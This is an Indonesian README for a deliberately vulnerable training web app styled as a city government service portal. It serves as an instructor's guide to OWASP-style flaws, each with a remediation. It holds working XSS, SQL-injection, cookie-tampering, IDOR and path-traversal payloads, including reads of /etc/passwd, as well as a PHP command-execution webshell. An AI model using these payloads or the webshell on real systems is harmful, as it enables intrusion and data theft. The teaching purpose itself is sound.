# 🏛️ DILAPOK Lab — Portal Resmi Dinas Layanan Publik Kota Nusantara
> **Laboratorium Keamanan Aplikasi Web Bertema Instansi Pemerintah (Untuk Pelatihan & Praktikum Cyber Security)**

Aplikasi web fiktif **"Dinas Layanan Publik & Pengaduan Kota Nusantara (DILAPOK)"** yang didesain secara visual menyerupai portal resmi instansi pemerintah daerah di Indonesia. Aplikasi ini **sengaja dirancang memiliki berbagai kerentanan umum (vulnerable by design)** untuk memfasilitasi pengajaran, demonstrasi eksploitasi, dan pelatihan analisis keamanan berbasis panduan **OWASP Top 10** dan **OWASP Web Security Testing Guide (WSTG)**.

---

## 🚀 Cara Menjalankan Lab

### Opsi 1: Menjalankan di Lokal (Tanpa Docker - Direkomendasikan)
Lab ini mendukung PHP 8.x bawaan sistem Windows / Linux / macOS secara langsung.

1. Jalankan script runner:
   ```powershell
   .\run-local.bat
   ```
   *Atau jalankan perintah manual:*
   ```powershell
   php -S 127.0.0.1:8000 -t app
   ```
2. Buka peramban (browser):
   👉 **http://127.0.0.1:8000**

> **Reset Lab ke Kondisi Awal:**
> Anda dapat mereset lab melalui script `.\reset-local.bat`, atau langsung membuka **Portal Instruktur** di browser:
> 👉 **http://127.0.0.1:8000/instruktur.php** (atau `/reset.php`)

---

## 🛠️ Endpoint Khusus Instruktur: Pembersihan & Reset Lab Otomatis

Tersedia endpoint khusus yang dirancang bagi **instruktur / pengawas ujian** untuk memantau aktivitas pentest peserta dan membersihkan website kembali ke kondisi awal secara instan setelah praktikum selesai.

* **URL Web Instruktur:** 👉 **`http://127.0.0.1:8000/instruktur.php`** (atau via alias **`http://127.0.0.1:8000/reset.php`**)
* **Tombol Akses Cepat:** Terdapat tombol hijau **"Portal Instruktur (Reset Lab)"** pada halaman [Panel Administrator (`admin.php`)](app/admin.php).
* **Kunci Otorisasi Instruktur:** `instruktur2026` *(otomatis terverifikasi jika sudah login sebagai admin)*.

### 📋 Fitur yang Disediakan pada Portal Instruktur:
1. **Audit Kondisi Lab Terkini (Live Monitor):**
   - Menghitung jumlah berkas di folder `uploads/` dan mendeteksi berkas skrip berbahaya (**Web Shell** `.php`, `.phtml`, dll.) yang diunggah peserta.
   - Menampilkan tabel berkas hasil eksploitasi peserta beserta tombol untuk memeriksa atau menghapus berkas tertentu.
   - Mendeteksi apakah terdapat serangan **Stored XSS** yang tersimpan di pangkalan data buku tamu.
2. **Pilihan Pembersihan (1-Click Actions):**
   - **Reset Total Lab (Bersihkan Semuanya):** Menghapus seluruh berkas di folder `uploads/` dan menyegarkan ulang pangkalan data SQLite ke kondisi bawaan awal.
   - **Hapus Seluruh Berkas Upload (Webshell):** Membersihkan folder repositori berkas tanpa mengubah database.
   - **Reset Pangkalan Data:** Mengosongkan data uji coba dan mengembalikan tabel `users`, `berita`, `laporan`, `tamu` (menghapus Stored XSS), `berkas_warga`, dan `pengumuman` ke seed default.
3. **Eksekusi Otomatis via Terminal / cURL (Tanpa Browser):**
   ```powershell
   # Reset Total Lab via cURL (Format JSON)
   curl.exe -s "http://127.0.0.1:8000/instruktur.php?key=instruktur2026&action=reset_all&format=json"

   # Hanya bersihkan berkas upload (webshell)
   curl.exe -s "http://127.0.0.1:8000/instruktur.php?key=instruktur2026&action=clean_uploads&format=json"

   # Hanya reset pangkalan data SQLite
   curl.exe -s "http://127.0.0.1:8000/instruktur.php?key=instruktur2026&action=reset_db&format=json"
   ```

---

### Opsi 2: Menjalankan Menggunakan Docker
Jika Anda ingin menjalankan di dalam kontainer yang terisolasi:

```powershell
docker compose up --build        # Buka http://127.0.0.1:8080
docker compose down -v           # Reset total (menghapus kontainer & volume)
```

---

## 👥 Data Akun Simulasi Bawaan

| Role / Peran | Nama Lengkap | Username | Password | Hak Akses Bawaan | Nilai Cookie `role` (Base64) |
|---|---|---|---|---|---|
| **Administrator** | Administrator Dinas | `admin` | `admin123` | Akses penuh Panel Pejabat, Rekap Seluruh Laporan, Buku Tamu, Verifikasi Berkas | `YWRtaW4=` |
| **Warga** | Budi Santoso | `budi` | `budi123` | Dashboard Warga, Unduh Formulir, Unggah Dokumen Persyaratan, Tiket Laporan Pribadi | `d2FyZ2E=` |
| **Warga** | Sari Wulandari | `sari` | `sari123` | Dashboard Warga, Unduh Formulir, Unggah Dokumen Persyaratan, Tiket Laporan Pribadi | `d2FyZ2E=` |

---

## 🏛️ Arsitektur Hak Akses & Matriks Fitur Portal DILAPOK

Aplikasi menerapkan pemisahan hak akses 3 tingkat (*3-Tier Access Control*):

### 1. AKSES PUBLIK (Pengunjung Belum Login)
Halaman dan layanan informasi umum yang dapat diakses oleh seluruh masyarakat tanpa otentikasi:
- **Beranda (`index.php`):** Halaman utama profil instansi, statistik layanan, pencarian warta kedinasan, dan running text pengumuman resmi.
- **Standar Layanan (`layanan.php`):** Maklumat pelayanan publik, standar operasional prosedur (SOP), dasar hukum, dan persyaratan administrasi perizinan terpadu (SPP).
- **Formulir Pengaduan Publik (`buat-laporan.php`):** Kanal registrasi tiket aduan masyarakat umum secara mandiri, dilengkapi fitur pelacakan progres tiket online menggunakan **Kode Tracking** (misal: `DLP-2026-XXXX`).
- **Masuk Portal (`login.php`):** Portal masuk otentikasi aparatur dan warga terdaftar.
- **Proteksi Halaman Sensitif:** Jika pengguna belum login mencoba membuka menu internal (`laporan.php`, `buku-tamu.php`, `unduh.php`, `upload.php`, atau `admin.php`), sistem tidak membocorkan data dan otomatis mengarahkan ke halaman Masuk Portal (`login.php?msg=auth_required`) dengan pesan peringatan otentikasi resmi.

### 2. PERAN WARGA (Wajib Login `role = 'warga'` / Cookie `d2FyZ2E=`)
Setelah masuk dengan akun warga, pengguna diarahkan ke dashboard warga (`profil.php`) dan memiliki akses:
- **Pusat Unduhan Formulir (`unduh.php`):** Repositori formulir resmi kedinasan yang dibutuhkan warga (Formulir IUMK, Template Surat Pengantar Kelurahan, Maklumat Pelayanan, dan Panduan Pengaduan).
- **Unggah Dokumen Persyaratan (`upload.php`):** Layanan pengunggahan berkas persyaratan administrasi warga dengan label verifikasi format dokumen (PDF, JPG, PNG; batas ukuran 5 MB), tabel riwayat berkas pribadi, serta badge status verifikasi (`Menunggu Verifikasi`, `Terverifikasi`, `Ditolak`).
- **Pemantauan Laporan Pribadi (`laporan.php`):** Memantau progres laporan yang diajukan oleh akun warga tersebut.
- **Batasan Akses Warga:** Warga dilarang mengakses **Panel Admin (`admin.php`)** dan **Buku Tamu Kedinasan (`buku-tamu.php`)**. Jika diakses, sistem menampilkan halaman resmi `403 — Akses Ditolak (Khusus Administrator)`.

### 3. PERAN ADMIN (Wajib Login `role = 'admin'` / Cookie `YWRtaW4=`)
Pejabat Administrator Dinas memiliki hak akses penuh terhadap seluruh fitur manajerial kedinasan:
- **Panel Pejabat Administrator (`admin.php`):**
  - **Ringkasan Statistik Eksekutif:** Total pengaduan, indeks kepuasan, dokumen terunggah, dan jumlah aparatur.
  - **Verifikasi Berkas Unggahan Warga:** Tinjau lampiran warga, setujui status (`Terverifikasi`), atau tolak dengan catatan verifikasi resmi.
  - **Manajemen Pengumuman:** Perbarui isi *running text* banner pengumuman dinas secara langsung.
  - **Audit Pegawai SIMPEG:** Pemantauan akun aparatur sipil terdaftar.
- **Pengawasan & Rekap Aduan Warga (`laporan.php`):**
  - Melihat seluruh aduan masyarakat dari seluruh kecamatan.
  - Filter status laporan secara cepat: `Semua`, `Baru`, `Diproses`, `Selesai`, `Ditolak`.
  - Mengubah status penanganan laporan dan menginput tanggapan resmi tindak lanjut dinas.
- **Buku Tamu Digital Kedinasan (`buku-tamu.php`):**
  - Rekapitulasi catatan kunjungan tamu aparatur dinas dan stakeholder instansi.
  - Pencarian dan filter jenis kunjungan (`Semua`, `Fisik`, `Daring`).
  - Formulir pencatatan buku tamu baru.
  - **Ekspor Data Kunjungan ke CSV (`buku-tamu.php?export=csv`).**
- **Pusat Unduhan & Repositori Berkas (`unduh.php` & `upload.php`):** Akses penuh ke seluruh arsip dokumen dinas.

---

## 🗺️ Matriks Endpoint & Titik Kerentanan

| Halaman / Endpoint | Akses Publik | Akses Warga | Akses Admin | Titik Kerentanan & Standar Keamanan |
|---|:---:|:---:|:---:|---|
| **`index.php`** | ✅ Ya | ✅ Ya | ✅ Ya | Reflected XSS (CWE-79) & SQLi LIKE (CWE-89) |
| **`layanan.php`** | ✅ Ya | ✅ Ya | ✅ Ya | Standar Layanan Publik Terbuka |
| **`buat-laporan.php`** | ✅ Ya | ✅ Ya | ✅ Ya | Registrasi Tiket & Pelacakan Online Kode Tracking |
| **`login.php`** | ✅ Ya | ✅ Ya | ✅ Ya | SQLi Authentication Bypass (CWE-89) |
| **`profil.php`** | ❌ (Redirect) | ✅ Ya | ✅ Ya | Dashboard Identitas & Quick Links Layanan |
| **`unduh.php`** | ❌ (Redirect) | ✅ Ya | ✅ Ya | Path Traversal / Local File Inclusion (LFI) (CWE-22) |
| **`upload.php`** | ❌ (Redirect) | ✅ Ya | ✅ Ya | Unrestricted File Upload → Remote Code Execution (CWE-434) |
| **`laporan.php`** | ❌ (Redirect) | ✅ (Milik Sendiri) | ✅ (Rekap Semua) | IDOR (CWE-639) & Numeric SQL Injection (CWE-89) |
| **`buku-tamu.php`** | ❌ (Redirect) | ⛔ 403 Ditolak | ✅ Ya | Stored XSS (CWE-79) & CSV Export Kunjungan |
| **`admin.php`** | ❌ (Redirect) | ⛔ 403 Ditolak | ✅ Ya | Broken Access Control & Cookie Tampering (CWE-285) |

---

## 📚 Panduan Pengajar: Peta & Detail Titik Kerentanan

Berikut adalah referensi lengkap untuk bahan pengajaran, demonstrasi kelas, dan evaluasi praktikum mahasiswa/peserta pelatihan:

---

### 1. Reflected Cross-Site Scripting (XSS)
- **Modul / URL:** `index.php?q=`
- **Standar:** OWASP WSTG-INPV-01 / CWE-79
- **Lokasi File:** [`app/index.php`](app/index.php) (Baris 24–33)
- **Akar Masalah:**
  Nilai parameter GET `q` langsung dicetak ke dalam dokumen HTML (`<b>$q</b>`) tanpa fungsi sanitasi atau encoding entitas HTML (`htmlspecialchars`).
- **Contoh Payload Uji Coba:**
  ```html
  <script>alert('XSS-Reflected-DILAPOK')</script>
  ```
  ```html
  <img src=x onerror="alert(document.cookie)">
  ```
  URL: `http://127.0.0.1:8000/index.php?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E`
- **Rekomendasi Remediasi:**
  Gunakan output encoding sebelum menampilkan input pengguna ke browser:
  ```php
  echo "Hasil pencarian: <b>" . htmlspecialchars($q, ENT_QUOTES, 'UTF-8') . "</b>";
  ```

---

### 2. SQL Injection (LIKE Query) & Verbose Error Leakage
- **Modul / URL:** `index.php?q=`
- **Standar:** OWASP WSTG-INPV-05, WSTG-ERRH-01 / CWE-89, CWE-209
- **Lokasi File:** [`app/index.php`](app/index.php) (Baris 42–62)
- **Akar Masalah:**
  Parameter `$q` digabungkan langsung secara konkatenasi string ke dalam klausa SQL `LIKE '%$q%'`. Blok `catch` juga menampilkan pesan galat mentah database SQLite ke halaman (`$e->getMessage()`).
- **Contoh Payload Uji Coba:**
  - **Memicu Error:** Masukkan karakter petik tunggal `'` pada kolom cari berita.
  - **Tampilkan Seluruh Berita (Boolean-based):**
    ```sql
    %' OR 1=1 --
    ```
  - **Ekstraksi Data Akun (UNION-based SQLi):**
    ```sql
    %' UNION SELECT 1, username || ' : ' || password, role FROM users --
    ```
- **Rekomendasi Remediasi:**
  Gunakan *Prepared Statement* (Parameterized Query) dan sembunyikan pesan error detail dari pengguna umum:
  ```php
  $stmt = $db->prepare("SELECT id, judul, isi FROM berita WHERE judul LIKE :q");
  $stmt->execute([':q' => "%$q%"]);
  ```

---

### 3. SQL Injection — Authentication Bypass
- **Modul / URL:** `login.php` (Metode POST)
- **Standar:** OWASP WSTG-INPV-05, WSTG-ATHN-04 / CWE-89
- **Lokasi File:** [`app/login.php`](app/login.php) (Baris 11–24)
- **Akar Masalah:**
  Nilai input `u` (username) dan `p` (password) langsung disisipkan ke dalam query `SELECT * FROM users WHERE username='$u' AND password='$p'`.
- **Contoh Payload Uji Coba:**
  - Isi form **Username:**
    ```text
    admin' --
    ```
  - Isi form **Password:** Bebas (misal: `123`)
  - Hasil: Penyerang berhasil masuk sebagai Administrator tanpa mengetahui kata sandi asli.
- **Rekomendasi Remediasi:**
  Gunakan parameterized query dan verifikasi hash password menggunakan `password_verify()`:
  ```php
  $stmt = $db->prepare("SELECT * FROM users WHERE username = ?");
  $stmt->execute([$u]);
  $user = $stmt->fetch();
  if ($user && password_verify($p, $user['password'])) { ... }
  ```

---

### 4. Broken Access Control & Privilege Escalation (Base64 Cookie Tampering)
- **Modul / URL:** Seluruh fitur admin (`admin.php`, `buku-tamu.php`, `laporan.php`) & `login.php`
- **Standar:** OWASP WSTG-ATHZ-02, WSTG-SESS-02, WSTG-CRYP-04 / CWE-285, CWE-565, CWE-312
- **Lokasi File:**
  - [`app/login.php`](app/login.php) (Baris 22: `setcookie('role', base64_encode($r['role']))`)
  - Seluruh endpoint terlindungi: `app/admin.php`, `app/buku-tamu.php`, `app/laporan.php`
- **Akar Masalah:**
  Peran (*role*) pengguna disimpan pada cookie peramban klien dengan nama `role`. Meskipun nilainya disamarkan (*obfuscated*) menggunakan Base64, enkripsi semacam ini bersifat dua arah (*reversible*) tanpa tanda tangan digital/kriptografi asimetris (HMAC), sehingga penyerang dapat dengan mudah mendekode, memanipulasi, dan memalsukan nilai peran menjadi `admin`.
- **Catatan Penting Base64 Padding (`YWRtaW4=` vs `YWRtaW43`):**
  - Kata `admin` terdiri dari 5 byte. Dalam standar Base64, setiap blok 3 byte diubah menjadi 4 karakter ASCII. Karena 5 byte menyisakan sisa 2 byte, Base64 menambahkan satu karakter padding `=` di ujung teks:
    - `"admin"` $\rightarrow$ `YWRtaW4=` *(akhiran tanda sama dengan)*
  - Jika seseorang meng-encode kata `"admin7"` (misal salah mengetik angka 7 atau mengira tanda sama dengan adalah angka 3/7), hasilnya adalah:
    - `"admin7"` $\rightarrow$ `YWRtaW43`
  - Di sistem lab ini, server mendukung format standar `YWRtaW4=`, format tanpa padding `YWRtaW4`, serta memberikan toleransi pada percobaan praktikum `YWRtaW43` (`admin7`) agar siswa tetap dapat menganalisis dan mempraktikkan eskalasi hak akses secara lancar.
- **Contoh Skenario Eksploitasi (Tantangan Siswa):**
  1. Masuk sebagai warga biasa (`budi` / `budi123`).
  2. Buka fitur administrator seperti `buku-tamu.php` atau `admin.php` → Muncul pesan `403 — Akses Ditolak (Khusus Administrator)`.
  3. Siswa memeriksa cookie peramban di tab **Application > Cookies** atau Console dan menemukan nilai `role=d2FyZ2E=`.
  4. Siswa mendekode nilai cookie di konsol browser:
     ```javascript
     atob("d2FyZ2E=") // Menghasilkan: "warga"
     ```
  5. Siswa membuat payload Base64 untuk peran `admin`:
     ```javascript
     btoa("admin")    // Menghasilkan: "YWRtaW4="
     ```
  6. Ubah cookie peramban melalui tab **Application > Cookies** atau Console:
     ```javascript
     document.cookie = "role=YWRtaW4=";
     ```
  7. Muat ulang (*refresh*) halaman `admin.php` atau `buku-tamu.php` → Seluruh fitur administrator berhasil terbuka (*Privilege Escalation*).
- **Rekomendasi Remediasi:**
  Simpan hak akses secara aman di sesi server (`$_SESSION['role']`), gunakan enkripsi kuat dengan kunci rahasia (*secret key*), dan terapkan atribut cookie `HttpOnly; Secure; SameSite=Strict`.

---

### 5. Insecure Direct Object Reference (IDOR) & Numeric SQL Injection
- **Modul / URL:** `laporan.php?id=`
- **Standar:** OWASP WSTG-ATHZ-04, WSTG-INPV-05 / CWE-639, CWE-89
- **Lokasi File:** [`app/laporan.php`](app/laporan.php) (Baris 223–275)
- **Akar Masalah:**
  1. **IDOR:** Pengguna akun warga hanya ditampilkan riwayat miliknya pada tabel, namun form pemanggilan lembar tiket memproses parameter numerik `id` milik siapapun tanpa validasi kepemilikan data (`user_id = $_SESSION['id']`). Akibatnya, warga biasa dapat mengakses lembar laporan milik warga lain atau catatan internal pejabat dinas.
  2. **SQLi Numerik:** Parameter `id` langsung ditempelkan ke query tanpa tanda kutip dan tanpa casting `(int)`: `SELECT * FROM laporan WHERE id=$id`.
- **Contoh Skenario & Payload:**
  - **Prasyarat:** Masuk sebagai warga (`budi` / `budi123`).
  - **Melihat Data Rahasia Pejabat (IDOR):**
    Buka `http://127.0.0.1:8000/laporan.php?id=3`.
    Data pelapor Administrator dan catatan rahasia kredensial server backup (`backup:Nusantara2026!`) akan terbongkar.
  - **SQL Injection UNION:**
    ```text
    http://127.0.0.1:8000/laporan.php?id=-1 UNION SELECT 1,2,username,password,role,status,tanggal,kode_tracking FROM users
    ```
- **Rekomendasi Remediasi:**
  Terapkan kontrol otorisasi kepemilikan data di sisi server (`WHERE id = ? AND user_id = ?`) dan gunakan prepared statements atau casting integer `(int)$_GET['id']`.

---

### 6. Stored Cross-Site Scripting (XSS)
- **Modul / URL:** `buku-tamu.php` *(Akses Administrator)*
- **Standar:** OWASP WSTG-INPV-02 / CWE-79
- **Lokasi File:** [`app/buku-tamu.php`](app/buku-tamu.php) (Baris 190–225)
- **Akar Masalah:**
  Pesan dan nama dari buku tamu disimpan ke database dan ditampilkan kembali pada tabel rekapitulasi tanpa melalui filter `htmlspecialchars()`.
- **Contoh Payload Uji Coba:**
  - Isi form **Nama Tamu:** `Pegawai Simulasi`
  - Isi form **Catatan Kunjungan:**
    ```html
    Pelayanan prima! <script>alert('Stored XSS - Admin Session Hijack: ' + document.cookie)</script>
    ```
  - Hasil: Skrip JavaScript tersimpan permanen di database. Setiap kali pejabat admin membuka halaman buku tamu, skrip akan dieksekusi oleh peramban admin.
- **Rekomendasi Remediasi:**
  Lakukan sanitasi entitas HTML saat data ditampilkan (*output encoding*):
  ```php
  echo htmlspecialchars($r['pesan'], ENT_QUOTES, 'UTF-8');
  ```

---

### 7. Path Traversal / Local File Inclusion (LFI)
- **Modul / URL:** `unduh.php?file=` *(Akses Warga & Admin)*
- **Standar:** OWASP WSTG-ATHZ-01, WSTG-ATHZ-02 / CWE-22
- **Lokasi File:** [`app/unduh.php`](app/unduh.php) (Baris 22–32)
- **Akar Masalah:**
  Fungsi `readfile($docDir . $f)` langsung membaca file dari parameter GET `file` tanpa memvalidasi direktori dasar atau membatasi karakter `../`.
- **Contoh Payload Uji Coba:**
  - **Prasyarat:** Masuk sebagai warga atau admin.
  - **Membaca Source Code Aplikasi:**
    `http://127.0.0.1:8000/unduh.php?file=../db.php`
  - **Mendownload Database SQLite Langsung:**
    `http://127.0.0.1:8000/unduh.php?file=../../data/app.db`
  - **Membaca Berkas Sistem (di Windows):**
    `http://127.0.0.1:8000/unduh.php?file=../../../../windows/win.ini`
  - **Membaca Berkas Sistem (di Linux/Docker):**
    `http://127.0.0.1:8080/unduh.php?file=../../../../etc/passwd`
- **Rekomendasi Remediasi:**
  Gunakan fungsi `basename()` dan whitelist daftar file yang diizinkan untuk diunduh:
  ```php
  $f = basename($_GET['file'] ?? '');
  $allowed = ['formulir-iumk.txt', 'template-surat-pengantar.txt', 'panduan.txt', 'maklumat.txt', 'sop-pengaduan.txt'];
  if (in_array($f, $allowed) && file_exists($docDir . $f)) {
      readfile($docDir . $f);
  }
  ```

---

### 8. Unrestricted File Upload → Remote Code Execution (RCE)
- **Modul / URL:** `upload.php` *(Akses Warga & Admin)*
- **Standar:** OWASP WSTG-BUSL-08, WSTG-BUSL-09 / CWE-434
- **Lokasi File:** [`app/upload.php`](app/upload.php) (Baris 26–48)
- **Akar Masalah:**
  Aplikasi memindahkan berkas yang diunggah langsung ke direktori publik `uploads/` tanpa memvalidasi ekstensi berkas, tipe MIME, atau isi konten file. Karena server web mengeksekusi file PHP di direktori tersebut, penyerang dapat mengunggah file PHP (Web Shell) untuk mendapatkan eksekusi perintah sistem operasi secara remote (*Remote Code Execution*).
- **Contoh Skenario Eksploitasi:**
  1. Masuk sebagai warga (`budi` / `budi123`) atau admin.
  2. Buka menu **Unggah Berkas** (`upload.php`).
  3. Siapkan file pengujian di komputer, misalnya `webshell.php`:
     ```php
     <?php
     if(isset($_GET['cmd'])){
         echo "<pre>";
         system($_GET['cmd']);
         echo "</pre>";
     } else {
         phpinfo();
     }
     ?>
     ```
  4. Unggah file tersebut melalui form pengunggahan berkas persyaratan.
  5. Aplikasi berhasil mengunggah dan menampilkan tautan repositori: `uploads/webshell.php`.
  6. Buka tautan tersebut di peramban:
     `http://127.0.0.1:8000/uploads/webshell.php?cmd=whoami`
  7. Perintah sistem operasi berhasil dieksekusi di server (*Remote Code Execution*).
- **Rekomendasi Remediasi:**
  - Batasi ekstensi berkas hanya untuk dokumen/gambar yang diizinkan (misal: `.pdf`, `.jpg`, `.png`).
  - Lakukan validasi MIME type dan integritas *magic bytes*.
  - Ubah nama file secara acak (*random hashing name*) dan simpan di luar *web root*.
  - Nonaktifkan eksekusi skrip PHP pada direktori penyimpanan berkas melalui konfigurasi server web (misal: `.htaccess` atau Nginx `location`).

---

### 9. Masalah Keamanan Umum Lainnya
- **Plaintext Password Storage (CWE-256):** Password pengguna pada database [`app/db.php`](app/db.php) disimpan dalam bentuk teks biasa tanpa fungsi hashing aman seperti `password_hash()`.
- **Tidak Adanya Proteksi CSRF (WSTG-SESS-05):** Seluruh formulir POST (`login.php`, `buku-tamu.php`, `upload.php`, `buat-laporan.php`, `laporan.php`, `admin.php`) tidak dilengkapi token anti-CSRF.
- **Ketiadaan Security Headers (WSTG-CONF-06):** Header keamanan modern seperti `Content-Security-Policy (CSP)`, `X-Frame-Options`, `X-Content-Type-Options`, dan atribut cookie `HttpOnly; SameSite=Strict` tidak diterapkan.

---

## 🎯 Contoh Rangkaian Skenario Praktikum (Attack Chain)

Untuk ujian praktik atau sesi *hands-on workshop*, Anda dapat memberikan alur misi bertingkat kepada peserta:

```
[Tahap 1: Reconnaissance & Enumeration]
  ├── Jelajahi portal publik: Beranda (index.php), Standar Layanan (layanan.php), Buat Aduan (buat-laporan.php)
  └── Uji akses menu internal sebelum login (laporan.php, buku-tamu.php, unduh.php, upload.php, admin.php) 
      -> Sistem mengarahkan secara aman ke login.php?msg=auth_required

[Tahap 2: Authentication Bypass / Privilege Escalation]
  ├── Jalur A: Bobol form login di login.php menggunakan SQL Injection (admin' --)
  └── Jalur B: Masuk sebagai warga biasa (budi / budi123) lalu manipulasi cookie:
      document.cookie = "role=YWRtaW4=" (Base64 dari 'admin') untuk membobol panel admin

[Tahap 3: Eksploitasi Pangkalan Aduan Warga (laporan.php)]
  ├── Masuk sebagai warga biasa
  ├── IDOR: Buka laporan.php?id=3 untuk membocorkan NIK & kredensial rahasia server backup
  └── SQLi Numerik: Ekstraksi seluruh tabel akun via laporan.php?id=-1 UNION SELECT ...

[Tahap 4: Eksploitasi Unduhan Dokumen (unduh.php)]
  └── Path Traversal / LFI: Akses unduh.php?file=../db.php untuk membaca source code dan pangkalan data SQLite

[Tahap 5: Remote Code Execution (upload.php)]
  └── Unggah Web Shell PHP melalui upload.php dan dapatkan eksekusi perintah sistem (RCE) di /uploads/
```

---

> ⚠️ **PERINGATAN:** Aplikasi ini dibuat **khusus untuk sarana pembelajaran, demonstrasi kelas, dan praktikum akademis**. Jangan pernah menerapkan pola pengkodean aplikasi ini pada lingkungan produksi (*production*).
